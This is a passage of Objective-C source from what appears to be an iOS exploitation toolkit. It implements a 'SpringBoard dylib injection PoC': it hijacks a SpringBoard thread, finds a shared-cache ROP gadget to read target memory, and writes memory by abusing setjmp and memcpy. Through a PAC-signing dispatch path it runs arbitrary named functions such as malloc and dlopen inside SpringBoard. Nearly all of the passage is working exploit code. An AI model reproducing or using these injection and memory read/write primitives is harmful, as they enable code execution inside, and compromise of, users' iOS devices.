                @"RC DUO CLEANUP dummy_quarantined=1 reason=mutex-or-unload-unproven reboot_required=1");
        }
    }
    if (MACH_PORT_VALID(pacSigner.thread)) {
        if (helperReleaseSafe && !pacSigner.optionsMarked) {
            RCDestroyPACSigner(&pacSigner);
        } else {
            gRCDuoWorkerIOQuarantined = YES;
            RCLog(logger,
                  @"RC DUO CLEANUP pac_signer_quarantined=1 reboot_required=1");
        }
    }
    if (!actionsMayBeInstalled) RCDestroyPort(exceptionPort);
    if (!success && error) {
        *error = operationError ?: RCError(99, @"Duo RemoteCall failed");
    }
    if (!success) {
        RCLog(logger, @"RC DUO FAIL error=%@",
              operationError.localizedDescription ?: @"unknown");
    }
    return success;
}

BOOL krw_duo_remote_call(void (^progress)(NSInteger),
                         krw_log_block_t logger, NSError **error) {
    return RCRunDuoRemoteCall(RCDuoRemoteOperationOverlayDemo, progress, NULL,
                              logger, error);
}

BOOL krw_duo_getpid(pid_t *remotePID,
                    krw_log_block_t logger, NSError **error) {
    if (!remotePID) {
        if (error) *error = RCError(2, @"getpid test requires an output PID");
        return NO;
    }
    *remotePID = -1;
    return RCRunDuoRemoteCall(RCDuoRemoteOperationGetPID, nil, remotePID,
                              logger, error);
}

BOOL krw_duo_overlay_control(BOOL enable,
                         void (^progress)(NSInteger),
                         krw_log_block_t logger, NSError **error) {
    return RCRunDuoRemoteCall(
        enable ? RCDuoRemoteOperationOverlayOn :
                 RCDuoRemoteOperationOverlayOff,
        progress, NULL, logger, error);
}

// ---------------------------------------------------------------------------
// Persistent general Duo session (SpringBoard dylib injection PoC)
//
// The app-side injection engine submits target function calls (malloc,
// dlopen, dlerror, free, ...) and target memory reads/writes to a dedicated
// session thread. That thread owns the parked SpringBoard main thread at the
// 0x401 return trap and executes each command through the exact same Duo
// target-key / no-ptrauth dispatch path the overlay uses. Nothing here
// targets any process other than SpringBoard.
// ---------------------------------------------------------------------------

typedef enum {
    RCDuoGeneralCommandNone = 0,
    RCDuoGeneralCommandCallName,
    RCDuoGeneralCommandRead,
    RCDuoGeneralCommandReadCString,
    RCDuoGeneralCommandWrite,
} RCDuoGeneralCommandKind;

typedef struct {
    pthread_mutex_t apiMutex;
    pthread_mutex_t mutex;
    pthread_cond_t cond;
    BOOL initialized;
    BOOL threadStarted;
    BOOL everReady;
    BOOL ready;
    BOOL failed;
    BOOL active;
    BOOL stop;
    BOOL commandPending;
    BOOL commandDone;
    BOOL commandOK;
    RCDuoGeneralCommandKind commandKind;
    char name[256];
    uint64_t args[8];
    uint64_t targetAddress;
    void *buffer;
    size_t size;
    uint64_t result;
    size_t resultSize;
    int errorCode;
    char errorMessage[512];
    pid_t targetPID;
    uint64_t generation;
    pthread_t thread;
} RCDuoGeneralSessionState;

static RCDuoGeneralSessionState gRCDuoGeneral;
static pthread_once_t gRCDuoGeneralInitOnce = PTHREAD_ONCE_INIT;
static __strong krw_log_block_t gRCDuoGeneralLogger;
static _Atomic uint64_t gRCDuoGeneralGeneration = 0;

static void RCDuoGeneralInitOnce(void) {
    pthread_mutex_init(&gRCDuoGeneral.apiMutex, NULL);
    pthread_mutex_init(&gRCDuoGeneral.mutex, NULL);
    pthread_cond_init(&gRCDuoGeneral.cond, NULL);
    gRCDuoGeneral.initialized = YES;
}

static void RCDuoGeneralStoreErrorLocked(int code, NSError *error) {
    gRCDuoGeneral.errorCode = code ?: 199;
    const char *message = error.localizedDescription.UTF8String;
    snprintf(gRCDuoGeneral.errorMessage, sizeof(gRCDuoGeneral.errorMessage),
             "%s", message ?: "Duo general session failed");
}

// Find a tiny shared-cache load gadget (ldr x0, [xN]; ret) that returns a
// qword from a target address. The app and SpringBoard share the dyld shared
// cache; RCDuoRemoteDispatch translates the local gadget address into
// SpringBoard's shared-cache slide.
static uint64_t RCDuoFindTargetLoadGadget(uint8_t *argumentRegister,
                                           uint64_t *localAddress,
                                           NSError **error) {
    static uint64_t cached = 0;
    static uint8_t cachedArg = 0;
    if (cached && localAddress && argumentRegister) {
        *localAddress = cached;
        *argumentRegister = cachedArg;
        return cached;
    }
    uint32_t imageCount = _dyld_image_count();
    for (uint32_t i = 0; i < imageCount; ++i) {
        const char *name = _dyld_get_image_name(i);
        if (!name ||
            (!strstr(name, "/usr/lib/") && !strstr(name, "/System/Library/"))) {
            continue;
        }
        const struct mach_header_64 *hdr =
            (const struct mach_header_64 *)_dyld_get_image_header(i);
        if (!hdr || hdr->magic != MH_MAGIC_64) continue;
        intptr_t slide = _dyld_get_image_vmaddr_slide(i);
        const struct load_command *cmd =
            (const struct load_command *)((const uint8_t *)hdr + sizeof(*hdr));
        for (uint32_t c = 0; c < hdr->ncmds; ++c) {
            if (cmd->cmd != LC_SEGMENT_64) {
                if (!cmd->cmdsize) break;
                cmd = (const struct load_command *)((const uint8_t *)cmd +
                                                    cmd->cmdsize);
                continue;
            }
            const struct segment_command_64 *seg =
                (const struct segment_command_64 *)cmd;
            if (!(seg->initprot & VM_PROT_EXECUTE) || seg->filesize < 8) {
                if (!cmd->cmdsize) break;
                cmd = (const struct load_command *)((const uint8_t *)cmd +
                                                    cmd->cmdsize);
                continue;
            }
            const uint8_t *base =
                (const uint8_t *)(uintptr_t)(slide + seg->vmaddr);
            uint64_t bytes = seg->filesize;
            for (uint64_t off = 0; off + 8 <= bytes; off += 4) {
                uint32_t second = 0;
                memcpy(&second, base + off + 4, sizeof(second));
                if (second != UINT32_C(0xD65F03C0)) continue; /* ret */
                uint32_t first = 0;
                memcpy(&first, base + off, sizeof(first));
                for (uint8_t n = 0; n < 8; ++n) {
                    if (first != (UINT32_C(0xF9400000) | ((uint32_t)n << 5)))
                        continue;
                    uint64_t gadget = (uint64_t)(uintptr_t)(base + off);
                    if (localAddress) *localAddress = gadget;
                    if (argumentRegister) *argumentRegister = n;
                    cached = gadget;
                    cachedArg = n;
                    return gadget;
                }
            }
            if (!cmd->cmdsize) break;
            cmd = (const struct load_command *)((const uint8_t *)cmd +
                                                cmd->cmdsize);
        }
    }
    if (error) *error = RCError(182,
        @"no shared-cache load gadget (ldr x0,[xN]; ret) was found");
    return 0;
}

static BOOL RCDuoGeneralReadTarget(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    uint64_t gadget, uint8_t gadgetArg,
    uint64_t address, void *buffer, size_t size,
    krw_log_block_t logger, NSError **error) {
    if (!size) return YES;
    uint8_t *dst = (uint8_t *)buffer;
    size_t offset = 0;
    while (offset < size) {
        uint64_t current = address + (uint64_t)offset;
        uint64_t aligned = current & ~UINT64_C(7);
        uint64_t value = 0;
        uint64_t args[8] = {0, 0, 0, 0, 0, 0, 0, 0};
        args[gadgetArg] = aligned;
        if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, gadget, args, 8,
                NULL, 0, &value, logger, error,
                @"general-session:read")) {
            return NO;
        }
        uint8_t bytes[8];
        memcpy(bytes, &value, sizeof(bytes));
        size_t base = (size_t)(current - aligned);
        size_t count = size - offset;
        if (count > sizeof(bytes) - base) count = sizeof(bytes) - base;
        memcpy(dst + offset, bytes + base, count);
        offset += count;
    }
    return YES;
}

static BOOL RCDuoGeneralReadCStringTarget(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    uint64_t gadget, uint8_t gadgetArg,
    uint64_t address, char *buffer, size_t maxSize, size_t *outLength,
    krw_log_block_t logger, NSError **error) {
    if (!buffer || !maxSize) {
        if (error) *error = RCError(197,
            @"general-session cstring buffer was invalid");
        return NO;
    }
    buffer[0] = '\0';
    size_t offset = 0;
    while (offset + 1 < maxSize) {
        uint64_t current = address + (uint64_t)offset;
        uint64_t aligned = current & ~UINT64_C(7);
        uint64_t value = 0;
        uint64_t args[8] = {0, 0, 0, 0, 0, 0, 0, 0};
        args[gadgetArg] = aligned;
        if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, gadget, args, 8,
                NULL, 0, &value, logger, error,
                @"general-session:read-cstring")) {
            return NO;
        }
        uint8_t bytes[8];
        memcpy(bytes, &value, sizeof(bytes));
        size_t base = (size_t)(current - aligned);
        for (size_t i = base; i < sizeof(bytes); ++i) {
            if (offset + 1 >= maxSize) break;
            char c = (char)bytes[i];
            buffer[offset++] = c;
            if (c == '\0') {
                if (outLength) *outLength = offset - 1;
                return YES;
            }
        }
    }
    buffer[maxSize - 1] = '\0';
    if (outLength) *outLength = maxSize - 1;
    return YES;
}

// Spill up to 80 bytes into `targetBuffer` through setjmp's callee-saved
// register save area (x19..x28), executed in SpringBoard.
static BOOL RCDuoGeneralWriteTargetTable(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    uint64_t targetBuffer, const void *table, size_t length,
    uint64_t setjmpFn, krw_log_block_t logger, NSError **error) {
    if (!targetBuffer || !table || !length || !setjmpFn) return NO;
    enum { RCDuoGeneralSpillBytes = 80 };
    NSUInteger spills = (length + RCDuoGeneralSpillBytes - 1) /
        RCDuoGeneralSpillBytes;
    for (NSUInteger spill = 0; spill < spills; ++spill) {
        uint64_t data[10] = {0};
        size_t amount = length - spill * RCDuoGeneralSpillBytes;
        if (amount > RCDuoGeneralSpillBytes)
            amount = RCDuoGeneralSpillBytes;
        memcpy(data, (const char *)table + spill * RCDuoGeneralSpillBytes,
               amount);
        uint64_t arguments[1] = {
            targetBuffer + spill * RCDuoGeneralSpillBytes,
        };
        if (!RCDuoRemoteDispatch(signer, targetThread,
                targetOriginalOptions, exceptionPort, pending, pendingActive,
                setjmpFn, arguments, 1, data, 10, NULL, logger, error,
                [NSString stringWithFormat:@"general-session:write-table-%lu",
                    (unsigned long)spill])) return NO;
    }
    return YES;
}

static BOOL RCDuoGeneralWriteTarget(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    uint64_t scratch, uint64_t setjmpFn, uint64_t memcpyFn,
    uint64_t address, const void *buffer, size_t size,
    krw_log_block_t logger, NSError **error) {
    const uint8_t *src = (const uint8_t *)buffer;
    size_t offset = 0;
    while (offset < size) {
        size_t count = size - offset;
        if (count > 80) count = 80;
        if (!RCDuoGeneralWriteTargetTable(signer, targetThread,
                targetOriginalOptions, exceptionPort, pending, pendingActive,
                scratch, src + offset, count, setjmpFn, logger, error)) {
            return NO;
        }
        uint64_t args[8] = {address + (uint64_t)offset, scratch,
                            (uint64_t)count, 0, 0, 0, 0, 0};
        uint64_t result = 0;
        if (!RCDuoRemoteDispatch(signer, targetThread,
                targetOriginalOptions, exceptionPort, pending, pendingActive,
                memcpyFn, args, 3, NULL, 0, &result, logger, error,
                @"general-session:write-memcpy")) {
            return NO;
        }
        offset += count;
    }
    return YES;
}

static BOOL RCDuoGeneralSessionLoop(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    pid_t targetPID, krw_log_block_t logger, NSError **error) {
    uint8_t gadgetArg = 0;
    NSError *gadgetError = nil;
    uint64_t gadget = RCDuoFindTargetLoadGadget(&gadgetArg, NULL,
                                                &gadgetError);
    uint64_t mallocFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "malloc");
    uint64_t memcpyFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "memcpy");
    uint64_t setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "setjmp");
    if (!setjmpFn)
        setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "_setjmp");
    if (!gadget || !mallocFn || !memcpyFn || !setjmpFn) {
        if (error) *error = gadgetError ?: RCError(185,
            @"general-session target memory targets were unavailable");
        return NO;
    }

    uint64_t mallocArgs[8] = {0x100, 0, 0, 0, 0, 0, 0, 0};
    uint64_t scratch = 0;
    if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, mallocFn, mallocArgs, 1,
            NULL, 0, &scratch, logger, error,
            @"general-session:scratch-malloc")) {
        return NO;
    }
    if (!scratch) {
        if (error) *error = RCError(186,
            @"general-session target scratch allocation returned NULL");
        return NO;
    }
    // Give every general-session call a clean 512 KiB stack in SpringBoard
    // instead of reusing the hijacked thread's stack, so dlopen constructors
    // and deep UIKit calls cannot collide with the target thread's frames.
    uint64_t stackArgs[8] = {0x80000, 0, 0, 0, 0, 0, 0, 0};
    uint64_t callStack = 0;
    if (RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, mallocFn, stackArgs, 1,
            NULL, 0, &callStack, logger, error,
            @"general-session:stack-malloc") &&
        callStack && callStack <= kDuoUserVAMask) {
        uint64_t top = (callStack + 0x80000 - 0x40) & ~UINT64_C(0xF);
        signer->callStackTop = top;
        RCLog(logger,
            @"RC DUO GENERAL_STACK base=0x%016llx top=0x%016llx size=0x80000",
            callStack, top);
    }

    BOOL workerReadSession = NO;
    if (gRCDuoWorkerIO && gRCDuoWorkerIO->fd >= 0) {
        NSError *readSessionError = nil;
        workerReadSession = RCDuoWorkerIOReadSessionBegin(gRCDuoWorkerIO,
                                                          &readSessionError);
        if (!workerReadSession) {
            RCLog(logger,
                  @"RC DUO GENERAL_READ_SESSION begun=0 error=%@",
                  readSessionError.localizedDescription ?: @"unknown");
        }
    }

    pthread_mutex_lock(&gRCDuoGeneral.mutex);
    gRCDuoGeneral.targetPID = targetPID;
    gRCDuoGeneral.ready = YES;
    gRCDuoGeneral.everReady = YES;
    gRCDuoGeneral.active = YES;
    gRCDuoGeneral.failed = NO;
    gRCDuoGeneral.stop = NO;
    gRCDuoGeneral.commandPending = NO;
    gRCDuoGeneral.commandDone = NO;
    gRCDuoGeneral.commandOK = NO;
    gRCDuoGeneral.generation = atomic_fetch_add_explicit(
        &gRCDuoGeneralGeneration, 1, memory_order_acq_rel) + 1;
    pthread_cond_broadcast(&gRCDuoGeneral.cond);
    pthread_mutex_unlock(&gRCDuoGeneral.mutex);

    RCLog(logger,
          @"RC DUO GENERAL_READY pid=%d gadget=0x%016llx arg=x%u scratch=0x%016llx",
          (int)targetPID, gadget, (unsigned)gadgetArg, scratch);
    unsigned long generalCallCount = 0;
    CFAbsoluteTime generalStarted = CFAbsoluteTimeGetCurrent();

    for (;;) {
        RCDuoGeneralCommandKind kind = RCDuoGeneralCommandNone;
        char name[256] = {0};
        uint64_t args[8] = {0, 0, 0, 0, 0, 0, 0, 0};
        uint64_t targetAddress = 0;
        void *buffer = NULL;
        size_t size = 0;

        pthread_mutex_lock(&gRCDuoGeneral.mutex);
        while (!gRCDuoGeneral.commandPending && !gRCDuoGeneral.stop) {
            pthread_cond_wait(&gRCDuoGeneral.cond, &gRCDuoGeneral.mutex);
        }
        if (gRCDuoGeneral.stop) {
            gRCDuoGeneral.commandPending = NO;
            pthread_cond_broadcast(&gRCDuoGeneral.cond);
            pthread_mutex_unlock(&gRCDuoGeneral.mutex);
            break;
        }
        kind = gRCDuoGeneral.commandKind;
        memcpy(name, gRCDuoGeneral.name, sizeof(name));
        memcpy(args, gRCDuoGeneral.args, sizeof(args));
        targetAddress = gRCDuoGeneral.targetAddress;
        buffer = gRCDuoGeneral.buffer;
        size = gRCDuoGeneral.size;
        gRCDuoGeneral.commandPending = NO;
        gRCDuoGeneral.commandDone = NO;
        pthread_mutex_unlock(&gRCDuoGeneral.mutex);

        BOOL ok = NO;
        NSError *commandError = nil;
        uint64_t result = 0;
        size_t resultSize = 0;
        switch (kind) {
            case RCDuoGeneralCommandCallName: {
                generalCallCount++;
                if ((generalCallCount % 100) == 0) {
                    RCLog(logger,
                        @"RC DUO PROGRESS calls=%lu last=%s elapsed_s=%.1f",
                        generalCallCount, name,
                        CFAbsoluteTimeGetCurrent() - generalStarted);
                }
                uint64_t function = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT,
                                                              name);
                if (!function) {
                    commandError = RCError(187,
                        [NSString stringWithFormat:
                            @"general-session symbol %s was not local", name]);
                    break;
                }
                ok = RCDuoRemoteDispatch(signer, targetThread,
                    targetOriginalOptions, exceptionPort, pending,
                    pendingActive, function, args, 8, NULL, 0, &result, logger,
                    &commandError,
                    [NSString stringWithFormat:@"general-session:call:%s",
                        name]);
                break;
            }
            case RCDuoGeneralCommandRead:
                ok = RCDuoGeneralReadTarget(signer, targetThread,
                    targetOriginalOptions, exceptionPort, pending,
                    pendingActive, gadget, gadgetArg, targetAddress, buffer,
                    size, logger, &commandError);
                break;
            case RCDuoGeneralCommandReadCString:
                ok = RCDuoGeneralReadCStringTarget(signer, targetThread,
                    targetOriginalOptions, exceptionPort, pending,
                    pendingActive, gadget, gadgetArg, targetAddress,
                    (char *)buffer, size, &resultSize, logger, &commandError);
                break;
            case RCDuoGeneralCommandWrite:
                ok = RCDuoGeneralWriteTarget(signer, targetThread,
                    targetOriginalOptions, exceptionPort, pending,
                    pendingActive, scratch, setjmpFn, memcpyFn, targetAddress,
                    buffer, size, logger, &commandError);
                break;
            default:
                commandError = RCError(188,
                    @"general-session received an unknown command");
                break;
        }

        pthread_mutex_lock(&gRCDuoGeneral.mutex);
        gRCDuoGeneral.commandOK = ok;
        gRCDuoGeneral.result = result;
        gRCDuoGeneral.resultSize = resultSize;
        if (!ok) RCDuoGeneralStoreErrorLocked(commandError.code, commandError);
        else {
            gRCDuoGeneral.errorCode = 0;
            gRCDuoGeneral.errorMessage[0] = '\0';
        }
        gRCDuoGeneral.commandDone = YES;
        pthread_cond_broadcast(&gRCDuoGeneral.cond);
        pthread_mutex_unlock(&gRCDuoGeneral.mutex);
    }

    if (workerReadSession) {
        RCDuoWorkerIOReadSessionEnd(gRCDuoWorkerIO, NULL);
    }

    pthread_mutex_lock(&gRCDuoGeneral.mutex);
    gRCDuoGeneral.ready = NO;
    gRCDuoGeneral.active = NO;
    pthread_cond_broadcast(&gRCDuoGeneral.cond);
    pthread_mutex_unlock(&gRCDuoGeneral.mutex);
    return YES;
}

static void *RCDuoGeneralThreadMain(void *argument) {
    (void)argument;
    NSError *error = nil;
    BOOL ok = RCRunDuoRemoteCall(RCDuoRemoteOperationGeneral, nil, NULL,
                                 gRCDuoGeneralLogger, &error);
    (void)ok;
    pthread_mutex_lock(&gRCDuoGeneral.mutex);
    if (!gRCDuoGeneral.everReady) {
        gRCDuoGeneral.failed = YES;
        RCDuoGeneralStoreErrorLocked(error ? (int)error.code : 194, error);
    }
    gRCDuoGeneral.threadStarted = NO;
    gRCDuoGeneral.active = NO;
    gRCDuoGeneral.ready = NO;
    pthread_cond_broadcast(&gRCDuoGeneral.cond);
    pthread_mutex_unlock(&gRCDuoGeneral.mutex);
    return NULL;
}

BOOL krw_duo_general_session_start(krw_log_block_t logger,
                                   NSError **error) {
    pthread_once(&gRCDuoGeneralInitOnce, RCDuoGeneralInitOnce);
    pthread_mutex_lock(&gRCDuoGeneral.apiMutex);
    pthread_mutex_lock(&gRCDuoGeneral.mutex);
    if (gRCDuoGeneral.threadStarted || gRCDuoGeneral.active) {
        pthread_mutex_unlock(&gRCDuoGeneral.mutex);
        pthread_mutex_unlock(&gRCDuoGeneral.apiMutex);
        if (error) *error = RCError(190,
            @"a Duo general session is already running");
        return NO;
    }
    gRCDuoGeneral.threadStarted = YES;
    gRCDuoGeneral.everReady = NO;
    gRCDuoGeneral.ready = NO;
    gRCDuoGeneral.failed = NO;
    gRCDuoGeneral.active = NO;
    gRCDuoGeneral.stop = NO;
    gRCDuoGeneral.commandPending = NO;
    gRCDuoGeneral.commandDone = NO;
    gRCDuoGeneral.commandOK = NO;
    gRCDuoGeneral.errorCode = 0;
    gRCDuoGeneral.errorMessage[0] = '\0';
    gRCDuoGeneral.targetPID = 0;
    gRCDuoGeneral.generation = 0;
    gRCDuoGeneralLogger = logger;
    int createResult = pthread_create(&gRCDuoGeneral.thread, NULL,
                                      RCDuoGeneralThreadMain, NULL);
    if (createResult != 0) {
        gRCDuoGeneral.threadStarted = NO;
        gRCDuoGeneral.failed = YES;
        RCDuoGeneralStoreErrorLocked(192, RCError(192,
            @"could not create the Duo general session thread"));
        pthread_cond_broadcast(&gRCDuoGeneral.cond);
        pthread_mutex_unlock(&gRCDuoGeneral.mutex);
        pthread_mutex_unlock(&gRCDuoGeneral.apiMutex);
        gRCDuoGeneralLogger = nil;
        if (error) *error = RCError(192,
            @"could not create the Duo general session thread");
        return NO;
    }
    while (!gRCDuoGeneral.ready && !gRCDuoGeneral.failed) {
        pthread_cond_wait(&gRCDuoGeneral.cond, &gRCDuoGeneral.mutex);
    }
    BOOL success = gRCDuoGeneral.ready && !gRCDuoGeneral.failed;
    if (success) {
        pthread_mutex_unlock(&gRCDuoGeneral.mutex);
        pthread_mutex_unlock(&gRCDuoGeneral.apiMutex);
        return YES;
    }
    int failureCode = gRCDuoGeneral.errorCode ?: 193;
    char failureMessage[512];
    memcpy(failureMessage, gRCDuoGeneral.errorMessage,
           sizeof(failureMessage));
    pthread_mutex_unlock(&gRCDuoGeneral.mutex);
    pthread_join(gRCDuoGeneral.thread, NULL);
    pthread_mutex_lock(&gRCDuoGeneral.mutex);
    gRCDuoGeneral.threadStarted = NO;
    gRCDuoGeneral.active = NO;
    gRCDuoGeneral.ready = NO;
    pthread_cond_broadcast(&gRCDuoGeneral.cond);
    pthread_mutex_unlock(&gRCDuoGeneral.mutex);
    gRCDuoGeneralLogger = nil;
    pthread_mutex_unlock(&gRCDuoGeneral.apiMutex);
    if (error) *error = RCError(failureCode,
        [NSString stringWithUTF8String:failureMessage] ?:
            @"Duo general session failed");
    return NO;
}

void krw_duo_general_session_stop(void) {
    pthread_once(&gRCDuoGeneralInitOnce, RCDuoGeneralInitOnce);
    pthread_mutex_lock(&gRCDuoGeneral.apiMutex);
    pthread_mutex_lock(&gRCDuoGeneral.mutex);
    if (!gRCDuoGeneral.threadStarted) {
        pthread_mutex_unlock(&gRCDuoGeneral.mutex);
        pthread_mutex_unlock(&gRCDuoGeneral.apiMutex);
        return;
    }
    gRCDuoGeneral.stop = YES;
    pthread_cond_broadcast(&gRCDuoGeneral.cond);
    pthread_mutex_unlock(&gRCDuoGeneral.mutex);
    pthread_join(gRCDuoGeneral.thread, NULL);
    pthread_mutex_lock(&gRCDuoGeneral.mutex);
    gRCDuoGeneral.threadStarted = NO;
    gRCDuoGeneral.active = NO;
    gRCDuoGeneral.ready = NO;
    gRCDuoGeneral.commandPending = NO;
    gRCDuoGeneral.commandDone = YES;
    pthread_cond_broadcast(&gRCDuoGeneral.cond);
    pthread_mutex_unlock(&gRCDuoGeneral.mutex);
    gRCDuoGeneralLogger = nil;
    pthread_mutex_unlock(&gRCDuoGeneral.apiMutex);
}

BOOL krw_duo_general_session_active(void) {
    pthread_once(&gRCDuoGeneralInitOnce, RCDuoGeneralInitOnce);
    pthread_mutex_lock(&gRCDuoGeneral.mutex);
    BOOL active = gRCDuoGeneral.threadStarted &&
        gRCDuoGeneral.ready && gRCDuoGeneral.active &&
        !gRCDuoGeneral.stop;
    pthread_mutex_unlock(&gRCDuoGeneral.mutex);
    return active;
}

pid_t krw_duo_general_session_pid(void) {
    pthread_once(&gRCDuoGeneralInitOnce, RCDuoGeneralInitOnce);
    pthread_mutex_lock(&gRCDuoGeneral.mutex);
    pid_t pid = gRCDuoGeneral.targetPID;
    pthread_mutex_unlock(&gRCDuoGeneral.mutex);
    return pid;
}

uint64_t krw_duo_general_session_generation(void) {
    pthread_once(&gRCDuoGeneralInitOnce, RCDuoGeneralInitOnce);
    pthread_mutex_lock(&gRCDuoGeneral.mutex);
    uint64_t generation = gRCDuoGeneral.generation;
    pthread_mutex_unlock(&gRCDuoGeneral.mutex);
    return generation;
}

static BOOL RCDuoGeneralSubmit(RCDuoGeneralCommandKind kind, const char *name,
                               const uint64_t *args, uint64_t targetAddress,
                               void *buffer, size_t size, uint64_t *result,
                               size_t *resultSize, NSError **error) {
    pthread_once(&gRCDuoGeneralInitOnce, RCDuoGeneralInitOnce);
    pthread_mutex_lock(&gRCDuoGeneral.apiMutex);
    pthread_mutex_lock(&gRCDuoGeneral.mutex);
    if (!gRCDuoGeneral.threadStarted || !gRCDuoGeneral.ready ||
        !gRCDuoGeneral.active || gRCDuoGeneral.stop) {
        pthread_mutex_unlock(&gRCDuoGeneral.mutex);
        pthread_mutex_unlock(&gRCDuoGeneral.apiMutex);
        if (error) *error = RCError(191,
            @"Duo general session is not active");
        return NO;
    }
    gRCDuoGeneral.commandKind = kind;
    gRCDuoGeneral.name[0] = '\0';
    if (name) snprintf(gRCDuoGeneral.name, sizeof(gRCDuoGeneral.name),
                       "%s", name);
    memset(gRCDuoGeneral.args, 0, sizeof(gRCDuoGeneral.args));
    if (args) memcpy(gRCDuoGeneral.args, args, sizeof(gRCDuoGeneral.args));
    gRCDuoGeneral.targetAddress = targetAddress;
    gRCDuoGeneral.buffer = buffer;
    gRCDuoGeneral.size = size;
    gRCDuoGeneral.commandOK = NO;
    gRCDuoGeneral.commandDone = NO;
    gRCDuoGeneral.commandPending = YES;
    gRCDuoGeneral.errorCode = 0;
    gRCDuoGeneral.errorMessage[0] = '\0';
    pthread_cond_broadcast(&gRCDuoGeneral.cond);
    while (!gRCDuoGeneral.commandDone) {
        pthread_cond_wait(&gRCDuoGeneral.cond, &gRCDuoGeneral.mutex);
    }
    BOOL ok = gRCDuoGeneral.commandOK;
    uint64_t observedResult = gRCDuoGeneral.result;
    size_t observedSize = gRCDuoGeneral.resultSize;
    int errorCode = gRCDuoGeneral.errorCode;
    char errorMessage[512];
    memcpy(errorMessage, gRCDuoGeneral.errorMessage, sizeof(errorMessage));
    gRCDuoGeneral.commandPending = NO;
    pthread_mutex_unlock(&gRCDuoGeneral.mutex);
    pthread_mutex_unlock(&gRCDuoGeneral.apiMutex);
    if (result) *result = observedResult;
    if (resultSize) *resultSize = observedSize;
    if (!ok && error) {
        *error = RCError(errorCode ?: 195,
            [NSString stringWithUTF8String:errorMessage] ?:
                @"Duo general command failed");
    }
    return ok;
}

BOOL krw_duo_general_call_name(const char *name, const uint64_t *args,
                               uint64_t *result, NSError **error) {
    if (!name || !name[0]) {
        if (error) *error = RCError(196,
            @"Duo general call name was empty");
        return NO;
    }
    return RCDuoGeneralSubmit(RCDuoGeneralCommandCallName, name, args, 0,
                              NULL, 0, result, NULL, error);
}

BOOL krw_duo_general_read(uint64_t address, void *buffer, size_t size,
                          NSError **error) {
    if (!buffer && size) {
        if (error) *error = RCError(197,
            @"Duo general read buffer was NULL");
        return NO;
    }
    return RCDuoGeneralSubmit(RCDuoGeneralCommandRead, NULL, NULL, address,
                              buffer, size, NULL, NULL, error);
}

BOOL krw_duo_general_read_cstring(uint64_t address, char *buffer,
                                  size_t maxSize, size_t *outLength,
                                  NSError **error) {
    if (!buffer || !maxSize) {
        if (error) *error = RCError(197,
            @"Duo general cstring buffer was NULL");
        return NO;
    }
    return RCDuoGeneralSubmit(RCDuoGeneralCommandReadCString, NULL, NULL,
                              address, buffer, maxSize, NULL, outLength,
                              error);
}

BOOL krw_duo_general_write(uint64_t address, const void *buffer, size_t size,
                           NSError **error) {
    if (!buffer && size) {
        if (error) *error = RCError(198,
            @"Duo general write buffer was NULL");
        return NO;
    }
    return RCDuoGeneralSubmit(RCDuoGeneralCommandWrite, NULL, NULL, address,
                              (void *)buffer, size, NULL, NULL, error);
}
